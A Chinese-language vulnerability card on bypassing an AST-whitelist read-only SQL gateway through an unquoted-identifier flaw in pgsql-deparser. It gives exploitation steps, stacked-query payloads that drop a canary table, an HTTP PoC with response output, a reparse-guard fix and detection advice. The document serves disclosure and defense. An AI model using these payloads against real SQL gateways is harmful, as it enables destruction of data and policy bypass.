---
id: web-generic-sqli-readonly-gateway-ast-whitelist-deparse-reparse-bypass
title: 只读 SQL 网关的 AST 校验与执行文本不一致：parseSync 只看到 1 条 SelectStmt，client.query(deparseSync(ast)) 却执行 SELECT; DROP（18.5.10 仍可打穿，+guard 重解析可拦）
type: scenario
domain: web
path: web/generic/sqli
technique: sql-gateway-ast-whitelist-deparse-output-mismatch
tags:
- sqli
- postgresql
- sql-gateway
- ast-whitelist
- readonly-bypass
- deparser
- simple-query
- stacked-queries
- reparse-guard
- nodejs
cve:
- CVE-2026-155170
affected_versions: 'pgsql-deparser 公告范围 13.19.0–<13.20.1、14.0.0–<14.2.1、15.0.0–<15.2.1、16.0.0–<16.2.2、17.1.0–<17.19.1、18.0.0–<18.5.10；原文实测 18.5.10 的 readonly JOIN 与 any RANGE 仍可绕（PR #414 四类位置），完整修复 18.5.11；plpgsql-deparser <18.3.16 同批修复'
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T18:58:40+08:00'
  notes: 已对照原文与截图（图04 13 组网关矩阵、图05 run_case readonly JOIN 200 与 SELECT->DROP、canary=false）核对：AST 白名单只看 parseSync 1 条 SelectStmt、执行 client.query(deparseSync(ast)) simple query 文本不一致，13 组矩阵（18.5.9 LISTEN/UNLISTEN/PREPARE、18.5.10 readonly JOIN 与 any RANGE、+guard 422、18.5.11 DEP=1 与 RANGE 报错）与原文一致。已将 affected_versions 由「公告 <18.5.10」修正为原文完整公告区间（13.19.0–<13.20.1、…、18.0.0–<18.5.10）+ 18.5.10 仍可绕/18.5.11 修复 + plpgsql-deparser <18.3.16，并同步 staging cards.json。dedup_review 与根因卡同 CVE 同 sink，但本卡为只读网关场景（HTTP 策略、13 组矩阵、+guard），触发环境与 PoC 不同，边界成立。未在本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-readonly-gateway-ast-whitelist-deparse-reparse-bypass/
draft: false
kb_aliases:
- 只读 SQL 网关绕过
- AST 白名单与执行文本不一致
- parseSync 通过 deparse 拆句
- JOIN USING 别名绕过只读
- deparse 重解析 guard
- 只读校验绕过
- client.query 多语句
- SQL 网关语句数白名单绕过
---

## 一句话结论

SQL 网关常见做法：输入先 `parseSync(sql)`，检查 `ast.stmts.length === 1`，只读策略再要求顶层节点是 `SelectStmt`，然后 `deparser.deparseSync(ast)` 得到 `deparsedSql` 并 `client.query(deparsedSql)`（simple query 字符串）。**校验看的是输入 AST，执行看的是 deparse 输出文本**——当 deparser 在某个标识符上漏引用（CVE-2026-155170）时，一条顶层为 `SelectStmt` 的 `SELECT * FROM t1 JOIN t2 USING (id) AS "a; DROP TABLE canary"` 能通过只读白名单，反解析成 `... AS a; DROP TABLE canary` 两条语句，`client.query` 把 `SELECT -> DROP` 都执行，HTTP 200 返回 `results` 两个元素、`canary` 被删；18.5.10 仍可绕过，18.5.11 才修复。输出侧加 `+guard`（对 `deparsedSql` 再 `parseSync`，`stmts.length !== 1` 或重解析报错就 422）会在连库前拦住。

## 原理

- **两套表示的顺序**（最小网关逻辑）：
  1. `ast = parseSync(sql)`，`inputStmts = ast.stmts.length`，`kind = Object.keys(ast.stmts[0].stmt)[0]`；`baseMode === 'readonly' && kind !== 'SelectStmt'` → 403；`inputStmts !== 1` → 400。
  2. `deparsedSql = deparser.deparseSync(ast)`；`reparsedStmts = parseSync(deparsedSql).stmts.length`；`guard && (reparseError || reparsedStmts !== 1)` → 422（不连库）。
  3. `client.query(deparsedSql)` → `node-postgres` 走 simple query，PostgreSQL 按 `;` 拆多条语句依次执行，驱动把结果拼成数组。
- **白名单为什么没拦住**：JOIN 别名的名字是 AST 里 `JoinExpr.join_using_alias.aliasname = "a; DROP TABLE canary"`；18.5.10 的 `JoinExpr` 第 4173 行 `let aliasStr = node.join_using_alias.aliasname;` 未引用，直接 `AS a; DROP TABLE canary`。输入 SQL 本身是 1 条合法 `SelectStmt`，`ast.stmts.length === 1` 与 `kind === 'SelectStmt'` 都成立；第二条 `DROP` 只在 deparse 文本里才出现，输入 AST 白名单看不见它。
- **18.5.10 `readonly + JOIN` 请求的实际响应**（原文实测）：`deparsed.sql = "SELECT *\nFROM t1\nJOIN t2 USING (id) AS a; DROP TABLE canary"`，`reparsed_stmts: 2`，`exec.error: null`，`exec.results`: `[{command:"SELECT", rowCount:1, rows:[{id:1}]}, {command:"DROP", rowCount:null}]`；`db_after: {"canary":false,"t1":true,"t2":true}`。调用方看到 HTTP 200 与正常查询结果，无顶层错误字段。
- **`any` 模式下另外两类**（不要求顶层 SelectStmt）：18.5.9 `LISTEN "a; DROP TABLE canary"` → `DEP=2`、`LISTEN -> DROP`；`UNLISTEN`、`PREPARE "p AS SELECT 1; DROP TABLE canary; --" AS SELECT 1` → `PREPARE -> DROP`。18.5.10 `CREATE TYPE my_range AS RANGE ("subtype = int4); DROP TABLE canary; --" = int4)` → `DEP=2`、`CREATE -> DROP`。
- **13 组网关矩阵（三版 deparser × 策略 × 载荷）**：
  - 18.5.9 `any`：LISTEN / UNLISTEN / PREPARE 均 HTTP 200、`DEP=2`、`LISTEN/UNLISTEN/PREPARE -> DROP`、`CANARY=false`。
  - 18.5.10：`any LISTEN` 200 `DEP=1` `CANARY=true`；`readonly LISTEN` 403 阻止、`CANARY=true`；**`readonly JOIN` 200 `DEP=2` `SELECT -> DROP` `CANARY=false`**；**`any RANGE` 200 `DEP=2` `CREATE -> DROP` `CANARY=false`**。
  - 18.5.11：LISTEN `DEP=1`、JOIN `DEP=1`、RANGE `DEP=1` 但 execute `ERR`（PostgreSQL 报 `type attribute ... not recognized`），`CANARY=true`。
  - `+guard`：18.5.9 `any+guard` LISTEN → 422 `blocked`（DEP=2，CANARY=true）；18.5.10 `readonly+guard` JOIN → 422 `blocked`（DEP=2，CANARY=true）；18.5.11 `readonly+guard` JOIN → 200 SELECT `DEP=1`，`CANARY=true`。
- **通用面**：凡是"先对用户 SQL 做 AST 白名单/只读判断 → 经 deparse/改写/格式化输出文本 → 再用字符串协议执行"的 SQL 网关、审计平台、改写器、调试面板，都可能有"校验对象 ≠ 执行对象"的缺口；即使输入是合法单语句，输出文本仍可能不是。guard 的本质是把校验对象拉回输出文本（再解析或归一化 AST 比对，后者能覆盖"单语句但语义漂移"）。

## 触发条件

- 网关/应用按上述模式工作：输入 `parseSync(sql)` 做语句数与 `SelectStmt` 白名单，执行 `client.query(deparser.deparseSync(ast))` 且不带绑定参数（simple query）。
- 依赖的 `pgsql-deparser` 存在漏引用（同 CVE-2026-155170：18.5.9、18.5.10 均存在；公告范围外 18.5.10 仍可经 JOIN 别名、range 别名、type option、ordered-set agg 四类位置利用）。
- 目标允许的顶层语句类型里有可注入位置：只读策略下的 `SelectStmt`（JOIN 别名）；`any` 策略下的 `LISTEN`/`UNLISTEN`/`PREPARE`/`CreateRangeStmt`（RANGE type option）。
- 没有输出侧 `+guard`（对 deparsedSql 再 `parseSync` 判语句数）或 guard 只比对输入 `ast.stmts`；身份/账号权限只决定第二条语句的效果（只读账号下 `DROP` 可能失败，`pg_sleep` 等仍可能生效）。

## 利用步骤

1. 识别网关策略：提交 `{"sql":"SELECT 1"}` 看响应字段（`input_stmts`/`input_stmt_kind`/`deparsed.reparsed_stmts`/`exec.results`）；非 SELECT 在 `readonly` 下若返回 403 "read-only policy: only SELECT is allowed"；输入 2 条语句返回 400 "only one statement is allowed"；`+guard` 命中返回 422 "deparse guard: statement boundary changed"。
2. 按模式选载荷：
   - `readonly`：`SELECT * FROM t1 JOIN t2 USING (id) AS "a; DROP TABLE canary"`（顶层仍 `SelectStmt`，`t1`/`t2` 有 `id` 列，第一条 SELECT 返回 1 行保证后续生效）。
   - `any`（18.5.9）：`LISTEN "a; DROP TABLE canary"`、`UNLISTEN "a; DROP TABLE canary"`、`PREPARE "p AS SELECT 1; DROP TABLE canary; --" AS SELECT 1`。
   - `any`（18.5.10）：`CREATE TYPE my_range AS RANGE ("subtype = int4); DROP TABLE canary; --" = int4)`。
3. `POST /query {"sql":"..."}`；观察 `deparsed.reparsed_stmts: 2`、`exec.results` 中 `SELECT -> DROP`（或 `LISTEN -> DROP`、`CREATE -> DROP`）、`exec.error: null`、HTTP 200。
4. 验证数据库终态：`select to_regclass('public.canary') is not null` → `false`，或 `db_after={"canary":false,"t1":true,"t2":true}`。
5. 对照：18.5.11 同载荷 `reparsed_stmts: 1`（alias 已加双引号）→ 只有一条 SELECT；`+guard` 下 18.5.9 LISTEN / 18.5.10 JOIN 返回 422 且不连库；18.5.11 `any RANGE` 重解析 1 条但数据库 `ERR`（`type attribute ... not recognized`）。
6. 注意 simple query 多条语句在隐式事务里执行，第一条必须成功（语法合法 + 权限足够）才轮到第二条；`any` 模式的第一条选 `LISTEN`/`PREPARE` 不需要表。

## PoC

```http
POST /query HTTP/1.1
Content-Type: application/json

{"sql":"SELECT * FROM t1 JOIN t2 USING (id) AS \"a; DROP TABLE canary\""}
```

18.5.10 `readonly` 模式实测响应（关键字段）：

```json
{
  "deparser_version": "18.5.10",
  "policy_mode": "readonly",
  "input": {
    "sql": "SELECT * FROM t1 JOIN t2 USING (id) AS \"a; DROP TABLE canary\"",
    "input_stmts": 1,
    "input_stmt_kind": "SelectStmt"
  },
  "deparsed": {
    "sql": "SELECT *\nFROM t1\nJOIN t2 USING (id) AS a; DROP TABLE canary",
    "reparsed_stmts": 2,
    "reparse_error": null
  },
  "exec": {
    "error": null,
    "results": [
      { "command": "SELECT", "rowCount": 1, "rows": [ { "id": 1 } ] },
      { "command": "DROP", "rowCount": null }
    ]
  }
}
```

单场景脚本（`run_case.js`）三版对照：18.5.10 `readonly` 输出 `HTTP 200`、`input: stmts=1 kind=SelectStmt`、`reparse_stmts: 2`、`exec_commands: SELECT -> DROP`、`db_after: {"canary":false,...}`；18.5.11 同载荷 `reparse_stmts: 1`、`exec_commands: SELECT`、`db_after: {"canary":true,...}`。

`+guard` 核心（最小复刻）：

```javascript
const deparsedSql = deparser.deparseSync(ast);
let reparsedStmts = null, reparseError = null;
try { reparsedStmts = parseSync(deparsedSql).stmts.length; }
catch (e) { reparseError = String(e.message).split('\n')[0]; }
if (guard && (reparseError || reparsedStmts !== 1)) {
  return send(res, 422, { error: 'deparse guard: statement boundary changed',
    deparsed: { sql: deparsedSql, reparsed_stmts: reparsedStmts, reparse_error: reparseError } });
}
```

本机未复跑（引用原文实验数据）。

## 变体与关联

- [[web-generic-sqli-pgsql-deparser-identifier-injection-simple-query]]：同一 CVE 的根因卡（deparser 哪些标识符字段漏 `QuoteUtils.quoteIdentifier`、payload 三种形状、受影响版本与 PR #413/#414）；本卡是"网关校验对象与执行对象不一致 → 只读策略被绕过"的场景卡。
- [[defense-hardening-sql-gateway-ast-whitelist-deparse-output-reparse-guard]]：完整修复/加固（升 18.5.11 与 18.3.16、输出重解析 guard、绑定参数、只读账号、嵌套依赖扫描、命令序列告警）。
- 变体：同一 CVE 下 `any` 模式的 `LISTEN`/`UNLISTEN`/`PREPARE`（18.5.9）与 `RANGE` type option（18.5.10）不依赖 SelectStmt；18.5.11 `RANGE` 重解析虽为 1 条，但 PostgreSQL 对 `"subtype = int4); DROP TABLE canary; --"` 报 `type attribute ... not recognized`，DDL 不执行。
- 变体：若网关 `+guard` 只检查 `parseSync(deparsedSql).stmts.length === 1`，仍可能放过"单语句但 AST 语义漂移"（归一化 AST 比对可覆盖）；若只检查输入 `ast.stmts` 而不检查输出则等于没有 guard。
- 边界：参数化/扩展协议（`client.query(sql, values)`、`QueryConfig`）不走 simple query 拆句，本路径不适用；只读数据库账号可让第二条 `DROP` 失败，但第二条若为 `SELECT pg_sleep(...)`、数据读取或可执行函数仍取决于账号权限，不能当安全保证。

## 检测与防御

- **输出侧 guard**：`parseSync(deparsedSql)` 后要求 `stmts.length === 1` 且无解析错误；更严格是比较去掉 `location`/`*_location`/`*_len` 的归一化 AST，拒绝"单语句但结构变化"。`+guard` 的代价是每请求多一次 parse；它把 18.5.9 LISTEN、18.5.10 JOIN 在连库前拦成 422。
- **执行侧**：用扩展查询协议/参数绑定（`client.query(sql, values)` 或 `QueryConfig`，走 Parse/Bind/Execute）替代把 deparse 文本当 simple query 字符串；标识符用白名单映射或安全引用（`pg-format` 一类）；只用独立只读数据库账号、关闭 `CREATE`/`TRUNCATE` 等不必要权限。
- **依赖侧**：升级 `pgsql-deparser >= 18.5.11`、`plpgsql-deparser >= 18.3.16`；检查 `pgsql-parser` 带入的 `pgsql-deparser`（`pgsql-parser@18.4.10` → 18.5.10 仍需升）以及二级 `node_modules` 残留的 18.5.9。
- **检测**：日志同时记录输入 SQL、deparsed SQL、输入/输出语句数、顶层节点类型、重解析错误、执行命令序列（`LISTEN -> DROP`、`UNLISTEN -> DROP`、`PREPARE -> DROP`、`SELECT -> DROP`、`CREATE -> DROP`）；对"输入 1 条、输出不是 1 条"、命令序列含 `->`、双引号标识符内含 `;`/`--`/`/*`/`)`/换行等请求告警；WAF 正则难识别，重点看双引号标识符内部与 deparse 输出。
- **响应**：结合执行账号权限判断影响；DDL 权限账号检查 `pg_class`/`pg_type` 与 `DROP`/`CREATE TYPE` 变更日志；只读账号也不能排除第二条为数据读取或 `pg_sleep`。
